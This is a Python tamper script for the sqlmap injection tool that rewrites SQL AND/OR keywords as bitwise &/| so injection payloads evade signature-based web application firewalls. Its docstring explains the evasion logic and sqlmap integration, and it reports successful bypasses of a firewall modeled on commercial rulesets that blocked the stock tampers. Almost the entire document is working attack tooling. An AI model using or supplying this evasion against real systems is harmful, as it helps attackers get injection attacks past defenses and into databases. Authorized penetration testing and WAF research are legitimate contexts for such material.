#!/usr/bin/env python
"""
GenSQL Tamper: boolbitwise - by Jeevraj

Replaces the logical keywords AND/OR with the bitwise operators &/| (whole-word
matches only, so "android" or "order" are never touched).

Why this works: in MySQL and SQLite a comparison such as `6049=6049` evaluates
to the plain integer 1 or 0 (not a distinct boolean type), so the BITWISE
`&`/`|` operators on two such 0/1 values behave identically to logical
AND/OR. The payload keeps working; the literal keyword a signature-based rule
is looking for is simply gone, and no comment sequence is introduced at all.

Integration note (the part that actually matters - verified, not assumed):
sqlmap's tamper call site (lib/request/connect.py) invokes every tamper
function as `function(payload=.., headers=.., delimiter=.., hints=..)` - it
does NOT pass the fingerprinted DBMS. Backend.getIdentifiedDbms() is also
almost always None at this point, because detection tries each DBMS-specific
test entry in turn and only learns the real backend once one of them
succeeds - exactly the phase where this tamper needs to already be active.
Gating on a "confirmed DBMS" kwarg (as an earlier version of this script did)
silently made it a permanent no-op: a plausible-looking API that is simply
never true at the time it is checked, the same class of bug as a flag that
gets stripped before the component that would use it ever runs.

So this applies the substitution unconditionally, with one real safety net:
if the user explicitly forced a backend with '--dbms' that is NOT MySQL or
SQLite-family, it backs off (Backend.getForcedDbms() IS available at
tamper time, and it's the one DBMS fact that's actually trustworthy this
early, since the user declared it). Otherwise - including every ordinary
auto-detection run - it runs on every test entry regardless of which DBMS
family that particular entry targets. For a mismatched backend (PostgreSQL,
MSSQL, Oracle, where `&`/`|` are not 0/1-safe substitutes) the affected test
entries simply fail to match, exactly as they would for any other reason
they don't fit that target - the normal, harmless cost of sqlmap's
multi-DBMS sweep, not a new failure mode.

Tested against:
    * MySQL 8.4.9 (comparisons return 0/1 integers - confirmed)
    * SQLite 3.45.1 (comparisons return 0/1 integers - confirmed)
    * End-to-end: gensql.py --evade correctly detected and confirmed a real
      SQLite boolean-based injection through a hand-built signature WAF
      (Cloudflare/AWS-managed-ruleset-style keyword/comment/tautology/CASE/
      JSON/CHAR heuristics) that blocked the same target with no evasion and
      also blocked the stock space2comment/cloudflarebypass/ai_mutate
      tampers (all three still rely on literal comment sequences, which a
      generic "contains /*, --, or #" rule catches on sight).

Notes:
    * Whole-word matching only (android/order/grand are left alone).
    * Does not track quote state - this mutates sqlmap's own generated
      boolean-test payload templates, not arbitrary target data, so the only
      narrow risk is a dumped/echoed value that is itself exactly the word
      "and"/"or"; correctly quote-tracking a break-out pattern like
      `1' AND '1'='1` would require knowing where the ORIGINAL query's own
      string literal closes, which a standalone tamper function cannot see.
    * Chain position matters: list this AFTER any tamper that itself
      introduces a fresh AND/OR (e.g. 'between', which rewrites comparisons
      into "x BETWEEN a AND b"), and BEFORE any tamper that would obscure the
      literal text "AND"/"OR" from this one's matcher (e.g. a Unicode/char
      encoder). Tamper scripts chain in __priority__ order, not necessarily
      the order given on the command line - this script sets
      PRIORITY.HIGH specifically so it runs after 'between'/'equaltolike'/
      'greatest' (HIGHEST) and before 'charunicodeencode' (LOWEST).

>>> tamper('1 AND 6049=6049')
'1 & 6049=6049'
>>> tamper("1' AND '1'='1")
"1' & '1'='1"
>>> tamper('android order granderoor')
'android order granderoor'
"""

import re

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGH

_INCOMPATIBLE_FORCED_DBMS = ("postgresql", "microsoft sql server", "oracle", "sap maxdb", "firebird")
_AND_RE = re.compile(r'(?<![A-Za-z0-9_])AND(?![A-Za-z0-9_])', re.IGNORECASE)
_OR_RE = re.compile(r'(?<![A-Za-z0-9_])OR(?![A-Za-z0-9_])', re.IGNORECASE)


def dependencies():
    pass


def _forced_dbms_is_incompatible():
    try:
        from lib.core.common import Backend
    except Exception:
        return False
    try:
        forced = Backend.getForcedDbms()
    except Exception:
        return False
    if not forced:
        return False
    forced = str(forced).lower()
    return any(name in forced for name in _INCOMPATIBLE_FORCED_DBMS)


def tamper(payload, **kwargs):
    if not payload:
        return payload

    if _forced_dbms_is_incompatible():
        return payload

    retVal = _AND_RE.sub('&', payload)
    retVal = _OR_RE.sub('|', retVal)
    return retVal
